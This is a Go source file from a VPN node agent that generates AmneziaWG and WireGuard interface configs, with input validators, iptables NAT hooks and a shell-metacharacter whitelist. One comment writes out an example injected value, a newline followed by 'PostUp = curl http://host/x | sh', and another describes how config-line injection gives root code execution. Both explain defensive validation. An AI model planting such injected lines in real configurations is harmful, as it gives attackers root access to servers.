// Package amneziawg implements CoreAdapter for AmneziaWG (DPI-resistant
// WireGuard fork). Slice 19 ships config generation and `awg syncconf`-based
// hot-reload, no kernel-module install or peer management yet (those land in
// the adapter and bootstrap commits).
//
// Obfuscation parameters split into two groups:
//   - Interface-immutable: S1-S4, H1-H4. Changing them requires bouncing every
//     client. Treated as set-once per inbound lifetime.
//   - Currently interface-fixed but client-tunable in upstream: Jc/Jmin/Jmax.
//     Phase 2 keeps them interface-wide for simplicity (matches bivlked's
//     installer); Phase 3 may diverge per-client if there's demand.
//
// Recommended defaults aim at Russian TSPU; admins override per-inbound in
// slice 23's editor (TSPU / Mobile / Custom presets).
package amneziawg

import (
	"encoding/base64"
	"errors"
	"fmt"
	"net/netip"
	"os"
	"path/filepath"
	"strings"

	"github.com/icecompany-tech/iceslab/apps/node/internal/atomicfile"
)

// allowedHookPrefixes is the strict whitelist of commands acceptable in
// PostUp/PostDown. awg-quick treats those fields as a shell command, so
// anything outside this list - pipes, redirects, &&, $(...), backticks,
// arbitrary binaries - is rejected with an error before render.
var allowedHookPrefixes = []string{
	"iptables ",
	"ip6tables ",
	"ip ", // `ip route add ...` etc.
	"sysctl ",
	"echo ", // common in install-time NAT setup snippets
}

// validatePostHook returns an error unless `cmd` either is empty or starts
// with one of `allowedHookPrefixes` AND contains no shell metacharacters.
// Empty string is fine, render emits an unused PostUp/PostDown line in
// that case, awg-quick treats it as a no-op.
func validatePostHook(cmd string) error {
	if cmd == "" {
		return nil
	}
	for _, ch := range []string{";", "&", "|", "$", "`", "\n", ">", "<"} {
		if strings.Contains(cmd, ch) {
			return fmt.Errorf("disallowed shell metacharacter %q in hook", ch)
		}
	}
	for _, p := range allowedHookPrefixes {
		if strings.HasPrefix(cmd, p) {
			return nil
		}
	}
	return fmt.Errorf("hook command must start with one of: %s", strings.Join(allowedHookPrefixes, ", "))
}

// InboundConfig is the static part of the AmneziaWG interface, generated once
// from admin settings (slice 23 will move these into the inbounds table) and
// kept constant across user mutations. Peer set is passed separately to
// renderConfig because it changes per AddUser/RemoveUser.
type InboundConfig struct {
	// Interface is the name of the awg device, e.g. "awg0". Must match what
	// `awg syncconf <iface>` will receive.
	Interface string

	// ListenPort is the public UDP port advertised to clients. Default 51820.
	ListenPort int

	// PrivateKey is the server's WireGuard private key (base64, 32 bytes raw).
	PrivateKey string

	// Address is the server's IP inside the tunnel, in CIDR form
	// (e.g. "10.0.0.1/24"). Must match the subnet the IP allocator
	// (panel-backend amneziawg.service) is handing out from.
	Address string

	// Address6 is the server's IPv6 inside the tunnel, in CIDR form
	// (e.g. "fd00:1::1/64"), from the profile's subnet6 (milestone 18.10).
	// Empty: no IPv6 on this interface, and the rendered file is the one of
	// before. Written as the second element of Address.
	Address6 string `json:",omitempty"`
	// NoNAT6 (milestone 18.11): Address6 is a prefix routed to the node, not a
	// private one. The default PostUp then has no IPv6 MASQUERADE and lets in
	// only replies to the peers. False is the NAT66 of milestone 18.10, and
	// absent from a state saved before.
	NoNAT6 bool `json:",omitempty"`

	// Plain renders an upstream-WireGuard interface (milestone 9.1) instead of
	// an AmneziaWG one: none of the obfuscation lines below is written, since
	// wg-quick refuses a config on the first key it does not know, and
	// validate() takes the H1-H4 rules away, whose whole purpose is keeping an
	// AWG interface apart from WireGuard. Stamped from Config.Protocol by New,
	// never from the panel wire.
	Plain bool

	// Junk parameters: currently interface-fixed in MVP.
	Jc   int // junk packet count
	Jmin int // junk packet size min
	Jmax int // junk packet size max

	// Magic header sizes: interface-immutable. Bouncing rotates all clients.
	S1, S2, S3, S4 int

	// Magic header values: interface-immutable, must be 32-bit and pairwise
	// distinct from one another and from WireGuard's defaults (1..4).
	H1, H2, H3, H4 uint32

	// I1-I5: optional v2.0 mimicry signature packets (hex strings).
	// When set, the kernel module emits these before the real handshake
	// to disguise the flow as QUIC / DNS / etc. Empty disables that
	// slot. Set via panel UI; flow through wire JSON to here, then
	// rendered into the awg-quick `[Interface]` block.
	I1, I2, I3, I4, I5 string

	// Optional NAT/forwarding setup. Each element is rendered as its own
	// `PostUp =` / `PostDown =` line (awg-quick runs them in order), and each
	// is validated by validatePostHook, so a multi-rule setup stays within
	// the strict no-shell-metacharacter whitelist instead of being chained
	// with `;`. If empty, defaults to FORWARD ACCEPT + MASQUERADE (see
	// withDefaults). Operators on tightly-firewalled hosts may override.
	PostUp   []string
	PostDown []string

	// Chain is the TPROXY hand-off of this interface's users to the chain
	// process (t07-wire), or nil when this node is no AmneziaWG entry. Not on
	// the inbound wire: it arrives as the push's userCore (ApplyCascade). Its
	// hooks go AFTER PostUp and BEFORE PostDown, so the interface's own
	// forwarding is in place before traffic is steered and stays until the
	// steering is gone.
	Chain *ChainTProxy

	// ChainClosed (milestone 21.1) is the reason this interface is drawn closed:
	// its entry was given no hand-off to the chain, so its forwarded traffic is
	// dropped (FORWARD -i %i -j DROP) rather than left to go out of the host.
	// Empty while it is not. Runtime state of CloseCascade, not on the wire and
	// not in the saved state: a restart is handed the stored push again and
	// refuses it again.
	ChainClosed string

	// Geometry, when set, makes this a 3.1 interface (t07-6): its block
	// replaces Jc..I5 above, and HeaderProtectionKey and the 3.1 timings come
	// with it. nil is 1.x, rendered byte for byte as before.
	Geometry *Geometry3
}

// Peer is a single [Peer] block. Generated from a panel `amneziawg_peers` row.
type Peer struct {
	PublicKey string
	// AllowedIP is the peer's IP in CIDR /32 form, e.g. "10.0.0.2/32".
	AllowedIP string
	// AllowedIP6 is the peer's IPv6 in CIDR /128 form (milestone 18.10), the
	// second element of its AllowedIPs. Empty for a peer with no IPv6, and
	// not rendered on an interface that has no Address6. Absent from a state
	// file written before it.
	AllowedIP6 string `json:",omitempty"`
	// PresharedKey is mixed into this peer's handshake (milestone 9.5); empty
	// renders no line at all: `PresharedKey = ` with nothing after it is not
	// "no key", wg-quick refuses it. A secret: String keeps it out of any log.
	PresharedKey string `json:",omitempty"`
}

// String is the peer without its secret, for %v in an error or a log line.
func (p Peer) String() string {
	return fmt.Sprintf("{PublicKey:%s AllowedIP:%s AllowedIP6:%s}", p.PublicKey, p.AllowedIP, p.AllowedIP6)
}

func (c *InboundConfig) withDefaults() InboundConfig {
	out := *c
	if out.Interface == "" {
		out.Interface = defaultInterface(out.Plain)
	}
	if out.ListenPort == 0 {
		out.ListenPort = 51820
	}
	// Address / Jc / Jmin / Jmax / S1-S4 used to have hardcoded defaults
	// here (10.0.0.1/24, 4, 40, 70, 72, 56, 32, 16), the TSPU-preset
	// values. That was wrong: zero is a legitimate value (operator wants
	// junk-obfuscation disabled), and the old subnet default collided
	// with some hosts' internal gateway. The panel UI now always sends explicit
	// values (per AmneziawgConfigSchema), so zero on the wire means
	// zero, not "use the default". Caught live cycle #6 2026-05-12:
	// admin set Jc=0 in UI to debug, server kept rendering Jc=4 because
	// of these defaults, handshake silently failed.
	// An interface handed to a chain (milestone 18.12) carries IPv6 only when the
	// hand-off steers it (Chain.IPv6): the address of a client IPv6 nothing
	// catches would leave this node around the cascade. The panel does not send
	// one then; this is what keeps a stale push from putting it back.
	if out.Chain != nil && !out.Chain.IPv6 {
		out.Address6, out.NoNAT6 = "", false
	}
	if len(out.PostUp) == 0 {
		// Two things are needed for a client to actually reach the internet:
		//
		//  1. FORWARD ACCEPT for the wg interface. Hosts running Docker or ufw
		//     ship a `FORWARD` policy of DROP (ufw's DEFAULT_FORWARD_POLICY,
		//     Docker's own chain), so forwarded packets from a wg peer are
		//     dropped even though the handshake (INPUT to the wg process)
		//     succeeds: the client shows "Connected" but has no internet.
		//     We INSERT at the top (`-I FORWARD 1`) rather than append,
		//     because on a ufw host `-A FORWARD` lands AFTER ufw's
		//     reject-forward chain and never matches. Caught live 2026-07-12
		//     on a DROP-policy node: AmneziaWG handshaked but no traffic flowed.
		//
		//  2. MASQUERADE on WAN egress. `! -o %i` matches packets exiting on ANY
		//     interface OTHER than the wg interface itself, i.e. real WAN
		//     egress. The earlier default used `-o %i` which MASQUERADE'd
		//     traffic going TO peers and never NAT'd the actual internet-bound
		//     traffic, so RX/TX was massively asymmetric (server forwarded
		//     decrypted requests with private src 10.x, responses never routed
		//     back). `! -o %i` works regardless of WAN iface name.
		//
		//     And ONLY for the peers' network (`-s`). E37, 25.09 on nl-01: `! -o
		//     %i` alone also matches loopback, and MASQUERADE on lo rewrites the
		//     source to the machine's first universe address. A `dig @127.0.0.53`
		//     left with src 85.192.41.157, systemd-resolved dropped it ("Got
		//     packet on unexpected (i.e. non-localhost) IP range"), xray resolved
		//     through that stub, and every vless host on the node was dead while
		//     the panel read ONLINE. Without a network to name (no Address) there
		//     is no MASQUERADE at all: the wide rule is the bug, not a fallback.
		out.PostUp = []string{
			"iptables -I FORWARD 1 -i %i -j ACCEPT",
			"iptables -I FORWARD 1 -o %i -j ACCEPT",
		}
		if peers := peerNetwork(out.Address); peers != "" {
			out.PostUp = append(out.PostUp, "iptables -t nat -A POSTROUTING -s "+peers+" ! -o %i -j MASQUERADE")
		}
		// IPv6 (milestone 18.10): the same three rules through ip6tables, NAT66
		// from the peers' private prefix to the node's own address. Only where
		// the interface has an IPv6 address at all.
		if peers6 := peerNetwork6(out.Address6); peers6 != "" && out.Chain != nil {
			// Handed to a chain (milestone 18.12): the client's IPv6 is steered
			// into the chain, so there is no direct way out to open: no FORWARD
			// accept and no MASQUERADE, nothing of the NAT66 rules. A real prefix
			// is reachable from outside, though, so a new connection towards the
			// peers is still dropped (and replies of the steered ones never come
			// by FORWARD); that one rule stays.
			if out.NoNAT6 {
				out.PostUp = append(out.PostUp, "ip6tables -I FORWARD 1 -o %i -j DROP")
			}
		} else if peers6 != "" {
			if out.NoNAT6 {
				// A real prefix (milestone 18.11): the peers are reachable from the
				// internet, so the base's unconditional `-o %i ACCEPT` would let
				// anyone open a connection to a client. Peers' traffic goes out as
				// is, what comes back in is only a reply (conntrack), and a new
				// connection towards the peers is dropped, even on a host whose
				// FORWARD policy is ACCEPT. Positions are explicit: the order is
				// the rule, a later `-I FORWARD 1` would put the DROP on top.
				out.PostUp = append(out.PostUp,
					"ip6tables -I FORWARD 1 -i %i -j ACCEPT",
					"ip6tables -I FORWARD 2 -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT",
					"ip6tables -I FORWARD 3 -o %i -j DROP")
			} else {
				out.PostUp = append(out.PostUp,
					"ip6tables -I FORWARD 1 -i %i -j ACCEPT",
					"ip6tables -I FORWARD 1 -o %i -j ACCEPT",
					"ip6tables -t nat -A POSTROUTING -s "+peers6+" ! -o %i -j MASQUERADE")
			}
		}
	}
	if len(out.PostDown) == 0 {
		out.PostDown = []string{
			"iptables -D FORWARD -i %i -j ACCEPT",
			"iptables -D FORWARD -o %i -j ACCEPT",
		}
		if peers := peerNetwork(out.Address); peers != "" {
			out.PostDown = append(out.PostDown, "iptables -t nat -D POSTROUTING -s "+peers+" ! -o %i -j MASQUERADE")
		}
		if peers6 := peerNetwork6(out.Address6); peers6 != "" && out.Chain != nil {
			if out.NoNAT6 {
				out.PostDown = append(out.PostDown, "ip6tables -D FORWARD -o %i -j DROP")
			}
		} else if peers6 != "" {
			if out.NoNAT6 {
				out.PostDown = append(out.PostDown,
					"ip6tables -D FORWARD -i %i -j ACCEPT",
					"ip6tables -D FORWARD -o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT",
					"ip6tables -D FORWARD -o %i -j DROP")
			} else {
				out.PostDown = append(out.PostDown,
					"ip6tables -D FORWARD -i %i -j ACCEPT",
					"ip6tables -D FORWARD -o %i -j ACCEPT",
					"ip6tables -t nat -D POSTROUTING -s "+peers6+" ! -o %i -j MASQUERADE")
			}
		}
	}
	return out
}

// peerNetwork is the IPv4 network of the interface Address, the one the peers
// are handed addresses from: 10.66.66.1/24 -> 10.66.66.0/24. Empty when the
// Address does not parse or is not IPv4 (the rule is iptables, not ip6tables).
func peerNetwork(address string) string {
	first, _, _ := strings.Cut(address, ",")
	p, err := netip.ParsePrefix(strings.TrimSpace(first))
	if err != nil || !p.Addr().Is4() {
		return ""
	}
	return p.Masked().String()
}

// peerNetwork6 is peerNetwork for the interface's Address6:
// fd00:1::1/64 -> fd00:1::/64. Empty when it is empty or not IPv6.
func peerNetwork6(address6 string) string {
	p, err := netip.ParsePrefix(strings.TrimSpace(address6))
	if err != nil || !p.Addr().Is6() || p.Addr().Is4In6() {
		return ""
	}
	return p.Masked().String()
}

// legacyMasqueradeDelete: the iptables arguments that delete the default
// MASQUERADE rule from before E37, `! -o <iface>` with no source, which also
// caught loopback. A node updated from before E37 still has it in POSTROUTING from
// the last `awg-quick up`, and the new PostDown names the narrow rule, so
// nothing takes the old one away but the adapter, explicitly.
func legacyMasqueradeDelete(iface string) []string {
	return []string{"-t", "nat", "-D", "POSTROUTING", "!", "-o", iface, "-j", "MASQUERADE"}
}

// validateWGKey enforces "looks like a WireGuard key": exactly 44 chars
// from the standard base64 alphabet, decodes to 32 bytes. Anything else
// (notably newlines, '[', '=' in wrong place, shell metacharacters) is
// rejected. Wave-14 #1: pre-wave panel-pushed PublicKey was written into
// awg-quick INI via fmt.Fprintf with no validation, so a '\n' in the value
// could close [Peer] and inject [Interface]/PostUp=sh -c ... → root RCE on
// every interface bring-up. Whitelist input format here defeats it.
func validateWGKey(s string) error {
	if len(s) != 44 {
		return fmt.Errorf("wg key must be 44 base64 chars (got %d)", len(s))
	}
	raw, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		return fmt.Errorf("wg key not valid base64: %w", err)
	}
	if len(raw) != 32 {
		return fmt.Errorf("wg key must decode to 32 bytes (got %d)", len(raw))
	}
	return nil
}

// validateAllowedIP enforces CIDR notation (e.g. "10.66.66.5/32"). Rejects
// anything net/netip can't parse, same wave-14 #1 RCE class as validateWGKey.
func validateAllowedIP(s string) error {
	if _, err := netip.ParsePrefix(s); err != nil {
		return fmt.Errorf("AllowedIP not a valid CIDR: %w", err)
	}
	return nil
}

// validateAllowedIP6 is validateAllowedIP for the IPv6 half of a peer: a /128
// of an IPv6 address, nothing else (a wider prefix would let the peer claim
// the network, and an IPv4 one belongs in AllowedIP).
func validateAllowedIP6(s string) error {
	p, err := netip.ParsePrefix(s)
	if err != nil {
		return fmt.Errorf("AllowedIP6 not a valid CIDR: %w", err)
	}
	if !p.Addr().Is6() || p.Addr().Is4In6() || p.Bits() != 128 {
		return fmt.Errorf("AllowedIP6 %q is not an IPv6 /128", s)
	}
	return nil
}

// validateIField enforces "looks like an AmneziaWG I-signature": either a plain
// hex string, or a 2.0 CPS (Custom Protocol Signature) built from the tags
// `<b 0xHEX>` (fixed bytes), `<r N>` (N random bytes) and `<t>` (timestamp),
// e.g. `<b 0xc00000000108><r 64><t>`, which mimics a QUIC Initial packet. Empty
// is allowed and means "slot disabled". The panel enforces the same character
// set (inbounds.schemas.ts ObfuscationSchema); keep the two in sync, or a value
// the panel accepts will be refused here and the inbound silently fails to apply.
//
// This is the same RCE class the WG-key and AllowedIP validators guard against:
// I1-I5 arrive over the panel-to-node wire and are written verbatim into the
// awg-quick INI's [Interface] block via fmt.Fprintf. A value carrying a newline
// (e.g. "aabb\nPostUp = curl http://host/x | sh") would close the I-line and
// inject a PostUp directive that awg-quick runs as root on interface bring-up.
// The set below is hex digits plus the CPS delimiters and tag letters only: it
// cannot form a newline, '[', '=' or any shell metacharacter, so neither INI
// nor PostUp injection is possible.
func validateIField(name, s string) error {
	for i := 0; i < len(s); i++ {
		c := s[i]
		ok := (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F') ||
			c == 'x' || c == 'X' || c == '<' || c == '>' || c == ' ' || c == 'r' || c == 't'
		if !ok {
			return fmt.Errorf("%s: disallowed byte at index %d (allowed: hex, or a 2.0 CPS like <b 0x..><r N><t>)", name, i)
		}
	}
	return nil
}

func (c *InboundConfig) validate() error {
	if c.PrivateKey == "" {
		return errors.New("PrivateKey is required")
	}
	if err := validateWGKey(c.PrivateKey); err != nil {
		return fmt.Errorf("PrivateKey: %w", err)
	}
	if c.Address6 != "" && peerNetwork6(c.Address6) == "" {
		return fmt.Errorf("Address6 %q is not an IPv6 CIDR", c.Address6)
	}
	if c.Plain {
		return c.validatePlain()
	}
	// A 3.1 interface is judged by the geometry's own table, which covers
	// everything below and more; its H are ranges, not the 1.x values.
	if c.Geometry != nil {
		return c.Geometry.validate()
	}
	for _, h := range []struct {
		name string
		val  uint32
	}{{"H1", c.H1}, {"H2", c.H2}, {"H3", c.H3}, {"H4", c.H4}} {
		if h.val == 0 {
			return fmt.Errorf("%s is required (must be a 32-bit value, non-zero, distinct from 1..4)", h.name)
		}
		if h.val <= 4 {
			return fmt.Errorf("%s=%d collides with WireGuard's default header values (1..4)", h.name, h.val)
		}
	}
	uniq := map[uint32]string{
		c.H1: "H1", c.H2: "H2", c.H3: "H3", c.H4: "H4",
	}
	if len(uniq) != 4 {
		return errors.New("H1-H4 must be pairwise distinct")
	}
	if c.Jmin > c.Jmax {
		return fmt.Errorf("Jmin (%d) must be <= Jmax (%d)", c.Jmin, c.Jmax)
	}
	for _, f := range []struct {
		name string
		val  string
	}{{"I1", c.I1}, {"I2", c.I2}, {"I3", c.I3}, {"I4", c.I4}, {"I5", c.I5}} {
		if err := validateIField(f.name, f.val); err != nil {
			return err
		}
	}
	return nil
}

// validatePlain is validate for an upstream-WireGuard interface. Every
// obfuscation knob must be unset: a value here means a caller mapped an AWG
// config onto a plain interface, and rendering it without the obfuscation would
// leave an operator believing a tunnel is hidden when it is not, so it fails
// instead. The same for a 3.1 geometry, which a plain interface does not carry.
// A cascade hand-off it does (milestone 21.1): the TPROXY form of 1.x.
func (c *InboundConfig) validatePlain() error {
	for _, f := range []struct {
		name string
		val  int
	}{{"Jc", c.Jc}, {"Jmin", c.Jmin}, {"Jmax", c.Jmax},
		{"S1", c.S1}, {"S2", c.S2}, {"S3", c.S3}, {"S4", c.S4}} {
		if f.val != 0 {
			return fmt.Errorf("%s=%d set on a plain WireGuard interface (obfuscation is AmneziaWG-only)", f.name, f.val)
		}
	}
	for _, f := range []struct {
		name string
		val  uint32
	}{{"H1", c.H1}, {"H2", c.H2}, {"H3", c.H3}, {"H4", c.H4}} {
		if f.val != 0 {
			return fmt.Errorf("%s=%d set on a plain WireGuard interface (magic headers are AmneziaWG-only)", f.name, f.val)
		}
	}
	for _, f := range []struct {
		name string
		val  string
	}{{"I1", c.I1}, {"I2", c.I2}, {"I3", c.I3}, {"I4", c.I4}, {"I5", c.I5}} {
		if f.val != "" {
			return fmt.Errorf("%s set on a plain WireGuard interface (mimicry packets are AmneziaWG-only)", f.name)
		}
	}
	if c.Geometry != nil {
		return errors.New("a 3.1 geometry set on a plain WireGuard interface")
	}
	return nil
}

// renderConfig produces a complete awg-quick config string for the given peers.
// Output is plain text (not JSON) because that's what `awg syncconf` and
// `awg-quick` consume. Peers are written in the order received, caller is
// expected to sort by IP if it wants stable diffs.
func renderConfig(inbound InboundConfig, peers []Peer) (string, error) {
	if err := inbound.validate(); err != nil {
		return "", err
	}
	cfg := inbound.withDefaults()

	var b strings.Builder
	fmt.Fprintln(&b, "[Interface]")
	fmt.Fprintf(&b, "PrivateKey = %s\n", cfg.PrivateKey)
	fmt.Fprintf(&b, "ListenPort = %d\n", cfg.ListenPort)
	if cfg.Address6 != "" {
		fmt.Fprintf(&b, "Address = %s, %s\n", cfg.Address, cfg.Address6)
	} else {
		fmt.Fprintf(&b, "Address = %s\n", cfg.Address)
	}
	switch {
	case cfg.Plain:
		// Plain WireGuard stops at the address: wg-quick rejects the whole file
		// on Jc, S1 or H1, so an AWG-shaped [Interface] block is not redundant
		// here, it keeps the interface from coming up.
	case cfg.Geometry != nil:
		// t07-6: the node's 3.1 block. MTU is awg-quick's key and the one the
		// geometry was minted for: S4 is paid out of it.
		lines, err := cfg.Geometry.interfaceLines()
		if err != nil {
			return "", err
		}
		fmt.Fprintf(&b, "MTU = %d\n", cfg.Geometry.MTU)
		for _, l := range lines {
			fmt.Fprintln(&b, l)
		}
	default:
		renderObfuscation1(&b, cfg)
	}
	return renderHooksAndPeers(&b, cfg, peers)
}

// renderObfuscation1 is the 1.x block, unchanged since before phase 7.
func renderObfuscation1(b *strings.Builder, cfg InboundConfig) {
	fmt.Fprintf(b, "Jc = %d\n", cfg.Jc)
	fmt.Fprintf(b, "Jmin = %d\n", cfg.Jmin)
	fmt.Fprintf(b, "Jmax = %d\n", cfg.Jmax)
	fmt.Fprintf(b, "S1 = %d\n", cfg.S1)
	fmt.Fprintf(b, "S2 = %d\n", cfg.S2)
	fmt.Fprintf(b, "S3 = %d\n", cfg.S3)
	fmt.Fprintf(b, "S4 = %d\n", cfg.S4)
	fmt.Fprintf(b, "H1 = %d\n", cfg.H1)
	fmt.Fprintf(b, "H2 = %d\n", cfg.H2)
	fmt.Fprintf(b, "H3 = %d\n", cfg.H3)
	fmt.Fprintf(b, "H4 = %d\n", cfg.H4)
	// I1-I5 are emitted only when non-empty, empty strings mean "no
	// mimicry packet for this slot", and awg-quick rejects empty hex.
	for i, val := range []string{cfg.I1, cfg.I2, cfg.I3, cfg.I4, cfg.I5} {
		if val != "" {
			fmt.Fprintf(b, "I%d = %s\n", i+1, val)
		}
	}
}

// renderHooksAndPeers is the rest of the file, the same for both generations.
func renderHooksAndPeers(b *strings.Builder, cfg InboundConfig, peers []Peer) (string, error) {
	// awg-quick evaluates PostUp/PostDown as a shell command, so anything
	// we render here runs as root on every interface bounce. PostUp/Down
	// are NOT accepted on the panel→node wire (see adapter.go ApplyInbound),
	// they only reach this point from install-time env on the VPS, which
	// is admin-controlled. We still hard-whitelist allowed command prefixes
	// here as defence-in-depth so a future maintainer who plumbs them
	// through the wire by accident can't accidentally introduce RCE.
	// Each command is validated and emitted as its own PostUp/PostDown line;
	// awg-quick runs them in order. This keeps every rule inside the strict
	// single-command whitelist (validatePostHook rejects ';' and friends).
	up, down := cfg.PostUp, cfg.PostDown
	if cfg.Chain != nil {
		hu, hd, err := chainTProxyHooks(*cfg.Chain)
		if err != nil {
			return "", err
		}
		up = append(append([]string{}, up...), hu...)
		down = append(append([]string{}, hd...), down...)
	}
	if cfg.ChainClosed != "" {
		hu, hd := chainClosedHooks(cfg.Address6 != "")
		up = append(append([]string{}, up...), hu...)
		down = append(append([]string{}, hd...), down...)
	}
	for _, cmd := range up {
		if err := validatePostHook(cmd); err != nil {
			return "", fmt.Errorf("PostUp: %w", err)
		}
		fmt.Fprintf(b, "PostUp = %s\n", cmd)
	}
	for _, cmd := range down {
		if err := validatePostHook(cmd); err != nil {
			return "", fmt.Errorf("PostDown: %w", err)
		}
		fmt.Fprintf(b, "PostDown = %s\n", cmd)
	}

	for _, p := range peers {
		if p.PublicKey == "" || p.AllowedIP == "" {
			return "", fmt.Errorf("peer with empty PublicKey or AllowedIP: %v", p)
		}
		if err := validateWGKey(p.PublicKey); err != nil {
			return "", fmt.Errorf("peer PublicKey: %w", err)
		}
		if err := validateAllowedIP(p.AllowedIP); err != nil {
			return "", fmt.Errorf("peer AllowedIP: %w", err)
		}
		fmt.Fprintln(b)
		fmt.Fprintln(b, "[Peer]")
		fmt.Fprintf(b, "PublicKey = %s\n", p.PublicKey)
		if p.PresharedKey != "" {
			// The same rule as a public key: 32 base64 bytes. It keeps a pushed
			// value from closing [Peer] and opening a section of its own.
			if err := validateWGKey(p.PresharedKey); err != nil {
				return "", fmt.Errorf("peer PresharedKey: %w", err)
			}
			fmt.Fprintf(b, "PresharedKey = %s\n", p.PresharedKey)
		}
		allowed := p.AllowedIP
		// The peer's IPv6 only where the interface has one: an address outside
		// any interface prefix routes nowhere.
		if p.AllowedIP6 != "" && cfg.Address6 != "" {
			if err := validateAllowedIP6(p.AllowedIP6); err != nil {
				return "", fmt.Errorf("peer AllowedIP6: %w", err)
			}
			allowed += ", " + p.AllowedIP6
		}
		fmt.Fprintf(b, "AllowedIPs = %s\n", allowed)
	}

	return b.String(), nil
}

// writeConfig atomically writes the awg config to disk via the shared
// atomicfile helper (fsync(file) + fsync(dir) for power-loss durability).
// Mode 0o600, file contains the server's private key.
func writeConfig(path string, blob string) error {
	dir := filepath.Dir(path)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return fmt.Errorf("mkdir %s: %w", dir, err)
	}
	return atomicfile.Write(path, []byte(blob), 0o600)
}
